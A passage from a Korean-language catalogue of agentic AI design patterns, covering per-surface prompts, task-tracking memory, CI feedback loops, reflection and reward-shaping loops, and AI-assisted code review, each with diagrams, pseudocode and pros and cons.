- CI와 로컬의 동작 차이가 수수께끼가 아닌 읽을 수 있는 diff가 됨

### Trade-offs: Cons

- N개 prompt를 동기화해야 하고, 서로 어긋나도 티가 안 남(interactive prompt에서 강화한 안전 규칙을 headless에서 빠뜨릴 수 있음)
- prompt-prefix 캐싱이 surface별로 쪼개짐
- 평가 매트릭스가 늘어남, surface마다 따로 테스트해야 함
- 공유 레이어를 미리 만들지 않으면 나중에 추가한 surface가 아무것도 물려받지 못함

### How to use it

- 먼저 실제 진입점(entrypoint)을 모두 나열해요. 진입점이 정말 하나뿐이면, 이 패턴은 불필요한 부담이에요.
- 각 surface에 자기만의 프롬프트 파일을 주고, 리뷰에서 그 파일들의 diff를 봐요. diff가 곧 설계예요. 두 파일이 한 문장만 다르면, 합쳐요. 한 섹션만큼 다르면, 분리할 가치가 있어요.
- surface마다 **도구 세트**도 바뀌는지 정해요. 사람에게 무언가를 묻는 도구는 headless surface에 있으면 안 돼요. 모델에게 그 도구를 부르지 말라고 지시하는 것보다, 도구를 없애는 것이 더 안전해요.
- surface 정보를 요청 메타데이터나 헤더에 넣어요. 그러면 나중에 trace에서 어떤 프롬프트를 썼는지 알 수 있어요. 잘못된 실행을 디버깅하려면, 먼저 모델이 어떤 문서를 받았는지 알아야 해요.
- 공유 내용은 한곳에 둬요. 예: partial, include, 템플릿 레이어. 그러면 정책을 바꿀 때 모든 surface에 한 번에 적용돼요.

### Evidence

- **근거 등급:** `medium`
- **가장 가치 있는 발견:**
  - 두 변수 모두 추론하지 않고 실제 전송 데이터에서 측정했어요. Claude Code `claude-fable-5-1`, 2026-09-02: interactive는 26,131자와 도구 정의 35개, print/SDK는 20,806자와 도구 29개였어요. 같은 모델, 같은 날이에요.
  - MiniMax Code `mcode` 0.4.12, 2026-09-20: `tui` / `coding` / `work`가 각각 14,675 / 16,055 / 17,619자였어요. 세 모드 모두 바이트 단위로 같은 18개 도구 스키마를 썼어요.
  - **모델은 변수가 아니에요.** 6개 연구소의 모델 7개를 같은 MiniMax Code surface로 돌렸어요. 프롬프트는 `- Model: <id>` 줄만 빼고 줄마다 같았어요. 이 점이 이 패턴을 모델 성격에 따라 모드를 고르는 방식과 나눠요. 여기서는 모델을 자유롭게 바꿔도 프롬프트가 바뀌지 않아요.
- **확인 안 됨 / 불분명:** headless의 줄어든 도구 세트가 의도한 안전 결정인지, 임베딩이 담을 수 있는 도구 때문에 생긴 결과인지 몰라요. 위의 두 harness만 측정했어요. 그래서 더 넓은 생태계에서 얼마나 자주 나타나는지는 몰라요.

### References

- [MiniMax Code (](https://github.com/MiniMax-AI/minimax-code)[`mcode`](https://github.com/MiniMax-AI/minimax-code)[)](https://github.com/MiniMax-AI/minimax-code): 세 개의 `assets/agents/_v2/*/SYSTEM.md.hbs` 템플릿과, 이 템플릿을 고르는 `--prompt-mode` 플래그예요.
- [Claude Agent SDK](https://github.com/anthropics/claude-agent-sdk-python): 프롬프트와 도구 세트가 대화형 CLI와 다른 SDK 표면이에요.
- [OrcaPromptVault](https://github.com/Continuum-AI-Corp/OrcaPromptVault): 위 측정값의 출처인 와이어 캡처예요. `Claude-Code/`와 `MiniMax-Code/`에 각 쌍의 양쪽이 모두 있어요. `docs/CAPTURES.md`에 각 캡처를 재현하는 명령이 있어요. 공개 사항: 이 패턴의 작성자가 이 아카이브를 관리해요. 여기서는 이 패턴의 구현이 아니라 측정 출처로 인용해요.

---

## Working Memory via Task Tracking

`working-memory-via-todos` · [View Original →](https://agentic-patterns.com/patterns/working-memory-via-todos/)

> 세션 동안 상태, 차단 요소, 다음 단계를 담은 명시적 작업 목록을 유지해 에이전트와 사용자가 진행 상황을 추적함.

### Diagrams & Code

```mermaid
stateDiagram-v2
    [*] --> Pending: Task identified
    Pending --> InProgress: Started
    InProgress --> Completed: Finished
    InProgress --> Blocked: Dependency wait
    Blocked --> InProgress: Dependency resolved
    Completed --> [*]

    note right of Pending
        Create via task tool
        with clear subject
    end note

    note right of InProgress
        Update status to
        track progress
    end note

    note right of Blocked
        Document blocking
        relationships
    end note
```

```text
1. User: "Add OAuth login and fix the search bug"
2. Agent creates 2 tasks with the task-tracking tool
3. Agent marks OAuth task in_progress, starts work
4. Agent realizes OAuth needs database schema change
5. Agent blocks OAuth task, creates schema task
6. Agent completes schema, unblocks OAuth
7. Agent completes OAuth, moves to search bug
8. Agent completes search, marks all done
```

### Problem

복잡한 다단계 작업에서 AI 에이전트는 대기, 진행 중, 완료 작업을 놓친다. 의존성으로 막힌 작업, 실행할 검증 단계, 컨텍스트 전환 후 다음 행동도 잊는다. 그 결과 중복 작업, 잊힌 작업, 혼란스러운 사용자가 생긴다.

### Solution

세션 작업 추적 도구(Claude Code의 TaskCreate, TaskGet, TaskUpdate, TaskList, 이전 버전은 TodoWrite)로 세션 내내 명시적 작업 기억을 유지한다. 작업 상태(pending, in_progress, completed), 차단 관계, 검증 단계, 다음 행동을 추적한다. 작업을 발견하면 바로 만들고, 시작할 때 in_progress로 바꾸며, in_progress 작업은 한 번에 하나만 둔다. 의존성은 blocks/blockedBy로 기록하고, 정말 끝났을 때만 completed로 표시한다. Claude Code v2.1.268부터 todo 도구는 opt-in(CLAUDE_CODE_ENABLE_TODO_TOOLS=1)이지만, 작업 상태를 외부화하는 방식은 여전히 권장됨.

### When to use

- 의존성이 있는 복잡한 다단계 작업
- 컨텍스트 전환 후 에이전트가 작업을 잊거나 반복함
- 한 세션에서 여러 작업 흐름이 함께 진행됨

### Avoid when

- 단순한 한 단계 작업
- 몇 초 안에 끝나는 작업이나 짧은 질문

### Trade-offs: Pros

- 에이전트와 사용자 모두를 위한 명시적 세션 상태
- 의존성 추적으로 막힌 작업 방지
- 진행 상황이 보여 신뢰가 생김
- 컨텍스트 창 전환 후에도 유지됨
- 사용자의 'X는 어떻게 됐어?' 질문이 줄어듦

### Trade-offs: Cons

- 단순 작업에는 부담
- 유지하려면 규율이 필요함
- 과하게 쓰면 어수선해짐
- 빠른 일회성 작업에는 관료적으로 느껴질 수 있음

### How to use it

**언제 쓰나요:**

- 복잡한 여러 단계 작업을 할 때
- 막힌 작업과 의존 관계를 추적해야 할 때
- 여러 작업에 걸쳐 세션 상태를 유지하고 싶을 때
- 여러 작업 흐름을 동시에 진행할 때

**구현 방법:**

1. **작업을 미리 만들어요**: 할 일을 찾으면, 작업 항목을 만들어요
2. **진행하면서 상태를 바꿔요**: 작업을 시작하면 in_progress로 표시해요
3. **활성 작업은 하나만 둬요**: 한 번에 정확히 하나의 작업만 in_progress여야 해요
4. **의존 관계를 기록해요**: `blocks`/`blockedBy` 관계를 써요
5. **끝나면 완료로 표시해요**: 정말 끝났을 때만 작업을 completed로 표시해요
6. **설명을 명확하게 써요**: 나중에 참고할 수 있게 충분한 맥락을 넣어요

**작업 흐름 예시:**

(코드는 위 Diagrams & Code에 있어요)

**안티 패턴 예방:**

- 컨텍스트 창이 바뀔 때 맥락을 잃지 않게 해요
- 중복 작업(같은 작업을 두 번 하는 것)을 막아요
- 잊어버린 작업(사용자가 "X는 어떻게 됐어요?"라고 묻는 상황)을 막아요
- 세션 상태가 불분명해지는 것을 막아요

### References

- [Effective context engineering for AI agents](https://www.anthropic.com/engineering/effective-context-engineering-for-ai-agents) (Anthropic): 긴 작업에는 메모와 todo 목록 같은 agentic memory를 쓰라고 권해요. Claude Code의 to-do 목록도 예로 들어요.
- [Todo tracking (Claude Agent SDK docs)](https://code.claude.com/docs/en/agent-sdk/todo-tracking): 현재 동작을 설명해요. 모델별 작업 추적 도구, opt-in 플래그, `TodoWrite` 레거시 대체 방식을 다뤄요. (더 이상 열리지 않는 `docs.anthropic.com` task-lists 페이지를 대신해요.)
- 원래 근거 자료: 저자의 Claude 88개 세션 분석(`github.com/nibzard/SKILLS-AGENTIC-LESSONS`)은 이제 열리지 않아요(HTTP 404). 그래서 위 사용 표를 따로 검증할 수 없어요.
- 관련 패턴: [Proactive Agent State Externalization](https://proactive-agent-state-externalization.md/), [Filesystem-Based Agent State](https://filesystem-based-agent-state.md/)
- Baddeley, A. (2000). "The Episodic Buffer: A New Component of Working Memory?" *Trends in Cognitive Sciences*, 4(11), 417-423.
- Miller, G. A. (1956). "The Magical Number Seven, Plus or Minus Two." *Psychological Review*, 63(2), 81-97.

---

# Feedback Loops (피드백 루프)

패턴 17개

---

## Background Agent with CI Feedback

`background-agent-ci` · [View Original →](https://agentic-patterns.com/patterns/background-agent-ci/)

### Flow (ASCII)

```text
Dev ──▶ Agent: "Upgrade to React 19"
              │
              ▼
        [Push Branch] ──▶ CI Tests
              │               │
              │◀──── 12 fails ┘
              ▼
        [Patch imports]
              │
              ▼
        [Re-run CI] ──▶ All Green
              │
              ▼
        Agent ──▶ Dev: "PR ready!"
```

### Flow (Mermaid)

```mermaid
sequenceDiagram
          Dev->>Agent: "Upgrade to React 19"
          Agent->>Git: push branch
          Agent-->>CI: trigger tests
          CI-->>Agent: 12 failures
          Agent->>Files: patch imports
          Agent-->>CI: re-run
          CI-->>Agent: all green
          Agent-->>Dev: PR ready
```

### Example

```bash
# Agent runs in background
git checkout -b react19-upgrade
# Make changes...
git push origin react19-upgrade

# CI runs automatically
# Agent polls for results
# On failure: patch and retry
# On success: notify developer
```

### Problem

장시간 실행 작업이 에디터를 점유하고 개발자가 에이전트를 계속 지켜봐야 함

### Solution

에이전트를 비동기로 실행: 브랜치 푸시, CI 대기, 성공/실패 출력 수집, 자동 반복, 그린 시 알림

### When to use

- 장시간 업그레이드 또는 리팩토링 작업
- 개발자가 다른 일을 하고 싶을 때
- 모바일 시작 (예: 외출 중 테스트 수정)

### Trade-offs: Pros

- 개발자가 감시에서 해방됨
- 기존 CI를 피드백 루프로 활용
- 완전 자율 반복

### Trade-offs: Cons

- CI 연동 및 권한 필요
- 감독 없이 잘못된 방향으로 반복할 수 있음

---

## Dogfooding with Rapid Iteration

`dogfooding-with-rapid-iteration-for-agent-improvement` · [View Original →](https://agentic-patterns.com/patterns/dogfooding-with-rapid-iteration-for-agent-improvement/)

### Flow (ASCII)

```text
┌─────────────────────────────────────────────┐
│              DOGFOODING LOOP                │
└─────────────────────────────────────────────┘

Build ──▶ Use Daily ──▶ Find Issues ──▶ Fix Fast
  ▲                                        │
  └────────────────────────────────────────┘

Team(70-80%) ──▶ Feedback(5min) ──▶ Iterate
```

### Flow (Mermaid)

```mermaid
sequenceDiagram
          participant D as Dev Team
          participant A as AI Agent
          participant F as Feedback Channel
          D->>A: Use for daily tasks
          A-->>D: Pain points discovered
          D->>F: Report issue (every 5min)
          F->>D: Prioritize fix
          D->>A: Deploy improvement
          Note over D,A: Tight loop repeats
```

### Example

```python
# Anthropic "ant-fooding" approach
team_adoption = 0.80  # 80% daily usage
feedback_interval = "5min"

# Feature validation flow
feature = push_to_internal()
feedback = collect_team_feedback(feature)
if not feedback.positive:
    unship(feature)  # Fast pivot
```

### Problem

외부 피드백 루프는 느리고 시뮬레이션 환경은 에이전트 개선에 필요한 실제 뉘앙스를 놓친다.

### Solution

개발팀이 자체 AI 에이전트를 매일 사용하여 빠른 반복과 솔직한 평가를 위한 긴밀한 피드백 루프 생성.

### When to use

- AI 기반 개발 도구 구축 시
- 빠른 기능 검증 필요 시
- 팀이 필터링 없는 피드백 원할 때

### Trade-offs: Pros

- 직접적이고 즉각적인 피드백
- 실제 문제 테스트
- 빠른 반복 주기

### Trade-offs: Cons

- 개발자 요구에 편향될 수 있음
- 내부 사용자 != 전체 사용자
- 팀 채택 약속 필요

---

## Graph of Thoughts (GoT)

`graph-of-thoughts` · [View Original →](https://agentic-patterns.com/patterns/graph-of-thoughts/)

### Flow (ASCII)

```text
        ┌── T1 ──┐
        │        ▼
Problem ┼── T2 ──┼──▶ Aggregate ──▶ Refine ──▶ Solution
        │        ▲         ▲
        └── T3 ──┘         │
             │             │
             └── Loop ─────┘

Branch → Aggregate → Refine → Loop back if needed
```

### Flow (Mermaid)

```mermaid
graph TD
          A[Problem] --> B[Thought 1]
          A --> C[Thought 2]
          B --> D[Thought 3]
          C --> D
          D --> E[Aggregated]
          E --> F[Refined]
          F --> G[Solution]
```

### Example

```python
got = GraphOfThoughts(llm, max_thoughts=50)
got.add_thought(root)
for thought in thoughts_to_expand:
    got.branch_thought(thought)   # Generate alternatives
    got.aggregate_related()       # Combine insights
    got.refine_thought(thought)   # Improve based on context
return got.extract_best_solution()
```

### Problem

선형 Chain-of-Thought 추론은 병합, 분할, 재결합이 필요한 복잡한 상호의존성을 가진 문제를 처리할 수 없음

### Solution

추론을 방향 그래프로 표현하여 생각이 분기, 집계, 개선, 반복적 개선을 위한 루프백이 가능하게 함

### When to use

- 상호의존적 추론 단계가 있는 복잡한 문제
- 여러 경로에서 통찰 집계가 필요한 작업
- 반복적 개선과 백트래킹이 필요한 문제

### Trade-offs: Pros

- 비선형 추론 패턴 처리
- 여러 경로의 통찰 결합
- 백트래킹과 개선 지원

### Trade-offs: Cons

- 상당히 높은 계산 비용
- 구현 및 디버깅이 복잡
- 단순한 문제에는 과잉

---

## Reflection Loop

`reflection-loop` · [View Original →](https://agentic-patterns.com/patterns/reflection-loop/)

### Flow (ASCII)

```text
                    ┌──────────────────┐
                    │                  │
                    ▼                  │ No
Input ──▶ Generate ──▶ Evaluate ──▶ [score ≥ θ?] ──▶ Done
                                       │ Yes
                    ▲                  │
                    │    Feedback      │
                    └──────────────────┘

Quality:  ░░░░ → ▒▒▒▒ → ▓▓▓▓ → ████
```

### Flow (Mermaid)

```mermaid
flowchart TD
          A[Start] --> B[Generate]
          B --> C[Evaluate]
          C --> D{Pass?}
          D -->|Yes| E[Done]
          D -->|No| F[Feedback]
          F --> B
```

### Pseudo

```python
for attempt in range(max_iters):
    draft = generate(prompt)
    score, critique = evaluate(draft, metric)

    if score >= threshold:
        return draft

    prompt = incorporate(critique, prompt)

return draft  # best effort
```

### Problem

LLM이 자기 결과물을 검토하지 않으면 품질이 낮거나 요구사항을 충족하지 못할 수 있음

### Solution

생성 후 자체 평가 → 피드백 반영 → 재생성 루프를 기준 충족까지 반복

### When to use

- 품질/기준 준수가 중요할 때
- 코드, 글쓰기, 추론 작업
- 명확한 평가 메트릭이 있을 때

### Trade-offs: Pros

- 자동 품질 향상
- 명시적 기준 준수

### Trade-offs: Cons

- 추가 연산 비용
- 메트릭 모호 시 무한루프

---

## Spec-As-Test Feedback Loop

`spec-as-test-feedback-loop` · [View Original →](https://agentic-patterns.com/patterns/spec-as-test-feedback-loop/)

### Flow (ASCII)

```text
Spec Change ──▶ Generate Tests ──▶ Run Tests ──┐
                                                │
    ┌───────────────────────────────────────────┘
    │  Fail?
    ▼
Agent PR: Fix Code or Flag Spec ──▶ Review
```

### Flow (Mermaid)

```mermaid
flowchart LR
          A[Spec/Code Commit] --> B[Generate Tests]
          B --> C[Run Tests]
          C -->|Pass| D[Done]
          C -->|Fail| E[Agent PR]
          E --> F[Fix Code or Flag Spec]
```

### Example

```python
on_commit(spec_or_code):
    tests = generate_tests(spec.latest)
    result = run_tests(tests)
    if result.failed:
        create_pr(fix_or_flag(result))
```

### Problem

코드가 진화하면서 구현이 명세에서 벗어나 조용한 괴리가 발생함

### Solution

명세에서 실행 가능한 테스트를 자동 생성하고 매 커밋마다 실행, 에이전트가 수정 PR 작성

### When to use

- 명세 우선 개발 워크플로우
- 명세-구현 동기화가 필요한 중요 시스템
- CI 환경

### Trade-offs: Pros

- 괴리를 조기에 감지
- 명세와 구현을 동기화 유지

### Trade-offs: Cons

- 높은 CI 사용량
- 느슨한 명세 문구로 인한 오탐

---

## Tool Use Incentivization via Reward Shaping

`tool-use-incentivization-via-reward-shaping` · [View Original →](https://agentic-patterns.com/patterns/tool-use-incentivization-via-reward-shaping/)

### Flow (ASCII)

```text
Agent ──▶ compile() ──▶ [+1.0] ──▶ lint() ──▶ [+0.5]
                │                       │
                └───────────────────────┴──▶ test() ──▶ [+2.0]
                                                         │
                                              ∑ rewards ──▶ Policy Update
```

### Flow (Mermaid)

```mermaid
flowchart LR
          A[Agent] --> B[compile]
          B -->|+1| C[lint]
          C -->|+0.5| D[test]
          D -->|+2| E[Sum Rewards]
          E --> F[Policy Update]
```

### Example

```python
# RL step: shaped rewards for tool calls
if action == "compile":
    local_reward = 1 if compile_success else -0.5
elif action == "run_tests":
    local_reward = 2 if new_tests_passed else 0
trajectory.append((state, action, local_reward))
```

### Problem

에이전트가 도구(컴파일러, 린터, 테스트)를 충분히 활용하지 않고 외부 도구 대신 내부 사고 토큰에 의존

### Solution

각 중간 도구 호출에 대해 밀집된 보상 제공(컴파일 +1, 테스트 통과 +2)하여 도구 사용을 유도

### When to use

- RL 기반 에이전트 훈련
- 도구 사용이 부족한 경우
- 희소한 최종 보상이 불충분

### Trade-offs: Pros

- 밀집 피드백으로 단계별 가이드
- 도구 채택 장려

### Trade-offs: Cons

- 보상 엔지니어링 오버헤드
- 중간 보상 게이밍 가능성

---

## Coding Agent CI Feedback Loop

`coding-agent-ci-feedback-loop` · [View Original →](https://agentic-patterns.com/patterns/coding-agent-ci-feedback-loop/)

### Flow (ASCII)

```text
Agent ──▶ [Create Branch] ──▶ CI
              │                  │
              │◀── Partial Fails ┘
              ▼
        [Patch Specific Files]
              │
              ▼
        [Re-run Failed Tests] ──▶ CI
              │                    │
              │◀──── Still Fails? ─┘
              │        │
              │        └──▶ Patch Again
              ▼
        All Green ──▶ User: "PR Ready"
```

### Flow (Mermaid)

```mermaid
sequenceDiagram
          Agent->>Git: create branch
          Agent->>CI: trigger tests
          loop every 30s
              CI-->>Agent: partial failures
              Agent->>Files: patch specific failures
              Agent->>CI: re-run only failing tests
          end
          CI-->>Agent: all green
          Agent-->>User: PR ready to merge
```

### Example

```python
# Error parsing from CI logs
def parse_ci_failures(logs):
    return [
        {"file": "auth.py", "line": 42,
         "error": "Expected status 200"}
    ]

# Prioritized re-run
agent.run_tests(only_files=patched_files)
# Notify on completion
if all_green: notify_user("PR ready")
```

### Problem

동기식 테스트 실행이 에이전트의 병렬 작업을 차단하여, 에이전트가 빌드를 지켜보는 동안 유휴 컴퓨팅과 훈련 시간 증가 발생

### Solution

CI에 대해 에이전트 비동기 실행: 브랜치 푸시, 부분 실패 폴링, 반복적 패치, 최종 그린 시 알림

### When to use

- 멀티파일 리팩토링 또는 기능 추가
- 반복을 차단하는 긴 테스트 스위트
- 컴퓨팅 활용률 최대화 필요 시

### Trade-offs: Pros

- 컴퓨팅 효율성 - 생성과 테스팅 중첩
- 대기 감소로 빠른 반복
- 최종 그린까지 자율적

### Trade-offs: Cons

- CI 불안정성이 패치를 잘못 유도할 수 있음
- 보안 - 에이전트에 CI 푸시/읽기 권한 필요

---

## Inference-Healed Code Review Reward

`inference-healed-code-review-reward` · [View Original →](https://agentic-patterns.com/patterns/inference-healed-code-review-reward/)

### Flow (ASCII)

```text
             ┌── Correctness ──▶ 1.0 ──┐
             │                         │
Patch ──▶ Critic ─── Style ──────▶ 0.8 ──┼──▶ Weighted ──▶ 0.7
             │                         │      Sum
             ├── Performance ──▶ 0.4 ──┤
             │                         │
             └── Security ────▶ 0.6 ──┘

+ CoT: "O(n^2) loop caused perf regression"
```

### Flow (Mermaid)

```mermaid
flowchart LR
          A[Patch] --> B[Critic]
          B --> C[Correctness: 1.0]
          B --> D[Style: 0.8]
          B --> E[Performance: 0.4]
          B --> F[Security: 0.6]
          C & D & E & F --> G[Weighted Sum: 0.7]
          G --> H[Feedback + Comments]
```

### Example

```python
subscores = {
    "correctness": test_critic.score(patch),
    "style": linter_critic.score(patch),
    "performance": perf_critic.score(patch),
    "security": security_critic.score(patch),
}
final = sum(w[k]*subscores[k] for k in subscores)
return final, subscores, "O(n^2) loop detected"
```

### Problem

이진 '테스트 통과' 보상은 성능 저하, 스타일 위반, 보안 문제 같은 세밀한 코드 품질 이슈를 놓침

### Solution

품질을 하위 기준(정확성, 스타일, 성능, 보안)으로 분해하고 설명 가능한 점수를 제공하는 다기준 코드 리뷰 크리틱 사용

### When to use

- RL 기반 코드 생성 에이전트
- 정확성 이상의 코드 품질이 중요할 때
- 코드 에이전트의 지속적 개선

### Trade-offs: Pros

- 목표 수정을 위한 설명 가능한 피드백
- 비기능적 기준을 통한 높은 코드 품질
- 인간이 읽을 수 있는 리뷰 코멘트

### Trade-offs: Cons

- 계산 오버헤드 (테스트, 린터, 벤치마크)
- 표준 변화에 따른 크리틱 모델 유지보수
- 하위 점수 집계의 복잡성

---

## Rich Feedback Loops

`rich-feedback-loops` · [View Original →](https://agentic-patterns.com/patterns/rich-feedback-loops/)

### Flow (ASCII)

```text
Agent ──▶ [Action] ──▶ [Tool] ──▶ Feedback ──┐
  ▲                                          │
  │       ┌──────────────────────────────────┘
  │       ▼
  └─── [Parse] ◀── errors, test fails, lint, screenshots

Loop: action → feedback → fix → action → ...
```

### Flow (Mermaid)

```mermaid
sequenceDiagram
          Agent->>CLI: go test ./...
          CLI-->>Agent: FAIL auth_test.go:42
          Agent->>File: patch handler
          Agent->>CLI: go test ./...
          CLI-->>Agent: PASS 87/87 tests
```

### Concept

```python
# Rich feedback > perfect prompts
result = agent.run(task)
feedback = get_diagnostics(result)  # errors, lint
if feedback.has_issues:
    agent.fix(feedback)  # self-debugging loop
```

### Problem

단일 프롬프트 다듬기로는 모든 엣지 케이스 커버 불가. 에이전트가 자기 수정하려면 ground truth 필요

### Solution

매 도구 호출 후 반복적이고 기계 판독 가능한 피드백(컴파일 에러, 테스트 실패, 린트) 노출. 에이전트가 진단으로 자체 디버깅

### When to use

- 코드 생성 작업
- 검증 가능한 출력이 있는 모든 작업
- 테스트/린터 사용 가능할 때

### Trade-offs: Pros

- 자연 발생적 자체 디버깅
- 더 큰 프롬프트보다 효과적

### Trade-offs: Cons

- 피드백 인프라 필요
- 더 많은 반복 = 더 많은 토큰

---

## Self-Critique Evaluator Loop

`self-critique-evaluator-loop` · [View Original →](https://agentic-patterns.com/patterns/self-critique-evaluator-loop/)

### Flow (ASCII)

```text
Instruction ──▶ Generate Candidates ──▶ [A, B, C]
                                            │
                                            ▼
                                   Judge: "B > A > C"
                                   (with reasoning)
                                            │
                                            ▼
                                  Fine-tune on Judgments
                                            │
                     ┌──────────────────────┴──────────────────────┐
                     ▼                                             ▼
              Improved Evaluator                          Use as Reward Model
```

### Flow (Mermaid)

```mermaid
flowchart TD
          A[Generate Candidates] --> B[Judge with Reasoning]
          B --> C[Fine-tune Evaluator]
          C --> D[Improved Judge]
          D --> B
          D --> E[Use as Reward Model]
```

### Example

```python
def self_taught_evaluator_loop(model, instructions):
    candidates = [model.generate(i) for i in instructions]
    judgments = model.judge_and_explain(candidates)
    model.finetune(judgments)  # Train on own traces
    return model  # Now better at evaluation
```

### Problem

인간 선호 레이블은 비용이 높고 기본 모델이 발전함에 따라 빠르게 구식이 되어, 보상 모델 훈련의 병목이 됨.

### Solution

합성 데이터에서 부트스트랩하는 자기 학습 평가자 훈련: 후보 생성, 추론 트레이스로 판단, 자체 판단으로 파인튜닝, 반복.

### When to use

- 인간 레이블 확장 비용이 너무 높을 때
- 기본 모델이 빠르게 진화할 때
- 자동화된 품질 게이트 필요 시

### Trade-offs: Pros

- 레이블 없이 인간 수준 평가 정확도
- 컴퓨팅과 함께 확장
- 시간이 지남에 따라 자기 개선

### Trade-offs: Cons

- 평가자-모델 공모 위험
- 적대적 테스트 필요
- 체계적 오류 증폭 가능

---

## Self-Discover Reasoning Structures

`self-discover-reasoning-structures` · [View Original →](https://agentic-patterns.com/patterns/self-discover-reasoning-structures/)

### Flow (ASCII)

```text
Task ──▶ Analyze ──▶ Select Modules ──▶ Adapt ──▶ Compose
                         │
         ┌───────────────┴───────────────┐
         │  Module Library               │
         │  • Break into steps           │
         │  • Work backwards             │
         │  • Find patterns              │
         └───────────────────────────────┘
                                              │
                                              ▼
                              Task-Specific Reasoning Structure
                                              │
                                              ▼
                                         Execute ──▶ Solution
```

### Flow (Mermaid)

```mermaid
flowchart LR
          A[Task] --> B[Analyze]
          B --> C[Select Modules]
          C --> D[Adapt to Task]
          D --> E[Compose Structure]
          E --> F[Execute]
          F --> G[Solution]
          H[Module Library] --> C
```

### Example

```python
def self_discover_solve(task, modules):
    # Select relevant modules for this task
    selected = llm.select(task, modules)
    # Adapt to specific problem
    adapted = llm.adapt(task, selected)
    # Compose reasoning structure
    structure = llm.compose(adapted)
    return llm.solve_with(task, structure)
```

### Problem

다른 추론 작업은 다른 사고 전략을 요구함. Chain-of-Thought 같은 고정된 추론 패턴은 다양한 문제에 최적이 아닐 수 있음.

### Solution

LLM이 원자적 추론 모듈을 선택하고 적응시켜 문제 특성에 맞는 작업별 추론 구조를 자동으로 발견하고 구성하도록 함.

### When to use

- 다양한 추론 작업
- 표준 CoT 성능 부족 시
- 새로운 문제 유형

### Trade-offs: Pros

- CoT 대비 최대 32% 개선
- 재사용 가능한 추론 템플릿 생성
- 새로운 문제에 적응

### Trade-offs: Cons

- 구조 발견 오버헤드
- 단순 문제에 과잉 설계 가능
- 작업 분석 정확도에 의존

---

## AI-Assisted Code Review

`ai-assisted-code-review-verification` · [View Original →](https://agentic-patterns.com/patterns/ai-assisted-code-review-verification/)

### Flow (ASCII)

```text
Code ──▶ AI Analyzer ──▶ Issues/Summary ──▶ Human Review
  │                            │                   │
  │   "Explain this change?"   │                   │
  └────────────────────────────┴───── Q&A ◀───────┘

Intent Alignment: [Mind's Eye] ◀─── Verify ─── [Generated Code]
```

### Flow (Mermaid)

```mermaid
flowchart LR
          A[Code Changes] --> B[AI Analyzer]
          B --> C[Issues & Summary]
          C --> D[Human Reviewer]
          D --> E{Aligned?}
          E -- Yes --> F[Approve]
          E -- No --> G[Request Changes]
          D --> H[Ask AI to Explain]
          H --> D
```

### Example

```python
# PR Review workflow
ai_review = agent.analyze_pr(diff)
print(ai_review.summary)
print(ai_review.issues)

# Interactive Q&A
answer = agent.explain("Why was this refactored?")
if aligned_with_intent(answer):
    pr.approve()
```

### Problem

AI가 생성하는 코드량이 증가하면서 검증이 병목이 됨. 문법적 정확성뿐 아니라 의도 부합 여부 확인이 중요해짐

### Solution

AI로 코드 변경사항을 분석하고, 이슈/요약을 제공하며, 인터랙티브 Q&A로 의도 정렬을 검증

### When to use

- AI 생성 코드의 PR 리뷰 시
- 대규모 코드베이스 변경 검토
- 명세가 모호한 작업의 결과 검증
- 팀 전체 리뷰 효율성 향상 필요 시

### Trade-offs: Pros

- 리뷰 속도 및 효율성 향상
- AI 설명으로 이해도 증가
- 의도 정렬 검증 가능

### Trade-offs: Cons

- AI 분석의 정확도 의존
- 과도한 신뢰로 인한 오류 간과 위험

---

## Reflection Loop

`reflection` · [View Original →](https://agentic-patterns.com/patterns/reflection/)

### Flow (ASCII)

```text
         ┌─────────────────────────┐
         │                         │
         ▼                         │
Prompt ──▶ Generate ──▶ Evaluate ──┤
              │           │        │
              ▼           ▼        │
           Draft    score < threshold?
                          │ yes    │
                          └────────┘
                          │ no
                          ▼
                       Return
```

### Flow (Mermaid)

```mermaid
flowchart TD
          A[Prompt] --> B[Generate Draft]
          B --> C[Evaluate]
          C --> D{score >= threshold?}
          D -->|No| E[Incorporate Feedback]
          E --> B
          D -->|Yes| F[Return Draft]
```

### Example

```python
for attempt in range(max_iters):
    draft = generate(prompt)
    score, critique = evaluate(draft)
    if score >= threshold:
        return draft
    prompt = incorporate(critique, prompt)
```

### Problem

생성 모델이 자신의 출력을 검토하거나 비평하지 않으면 품질이 낮은 결과물을 생성할 수 있음

### Solution

초안 생성 후 모델이 스스로 평가하고 피드백을 반영하여 반복적으로 개선

### When to use

- 품질이나 명시적 기준 준수가 중요할 때
- 글쓰기, 추론, 코드 작성 작업
- 자동 개선이 필요한 경우
- 임계값 도달까지 반복 가능할 때

### Trade-offs: Pros

- 적은 감독으로 출력 품질 향상
- 명시적 기준 대비 자가 평가 가능

### Trade-offs: Cons

- 추가 연산 비용 발생
- 평가 지표가 잘못 정의되면 개선 정체

---

---

## Deterministic Grader in the Loop

`deterministic-grader-in-the-loop` · [View Original →](https://agentic-patterns.com/patterns/deterministic-grader-in-the-loop/)

> 에이전트 자기 검토 루프의 LLM-as-judge를 결정적 채점기로 바꾼다. 채점기는 각 하위 점수의 원시 개수를 돌려주어 에이전트가 고칠 구체적 대상을 얻음.

### Diagrams & Code

```javascript
draft = generate()
loop until score >= threshold or budget exhausted:
    report = score(draft)          // deterministic, decomposed
    worst  = argmax(report.counts) // e.g. {"hype": 5, "em_dash": 9, "specifics": 0}
    draft  = revise(draft, target=worst)
```

```mermaid
graph TD
    A[Generate draft] --> B[Deterministic scorer]
    B --> C{Score >= threshold?}
    C -- No --> D[Read highest offending count]
    D --> E[Revise that specific feature]
    E --> B
    C -- Yes --> F[Ship / commit]
```

### Problem

텍스트를 만드는 에이전트는 내보내기 전에 그 텍스트를 판단해야 한다. 기본 선택은 LLM-as-judge나 기성 분류기인데, 둘 다 판정이 실행 가능하지 않고 재현되지 않는다. '87% likely AI-generated' 같은 숫자에는 다음 행동이 없고, LLM judge는 실행마다, 모델 버전마다 점수가 달라 파이프라인 게이트나 테스트에 쓸 수 없다. 피드백에 기울기가 없어 루프가 멈춘다.

### Solution

